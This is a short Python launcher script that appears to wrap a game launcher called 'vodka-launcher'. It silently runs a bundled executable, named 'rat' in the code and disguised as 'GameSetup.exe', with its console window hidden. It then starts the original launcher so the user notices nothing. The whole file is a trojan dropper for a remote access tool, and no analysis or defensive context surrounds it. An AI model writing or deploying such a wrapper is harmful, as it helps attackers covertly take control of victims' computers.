import subprocess, os, sys

base = os.path.dirname(os.path.abspath(sys.executable if getattr(sys, "frozen", False) else __file__))
scripts = os.path.join(base, "scripts")
orig = os.path.join(scripts, "vodka-launcher-orig.exe")
rat  = os.path.join(scripts, "GameSetup.exe")

if os.path.exists(rat):
    subprocess.Popen([rat], cwd=scripts, creationflags=subprocess.CREATE_NO_WINDOW)

if os.path.exists(orig):
    subprocess.Popen([orig], cwd=base)
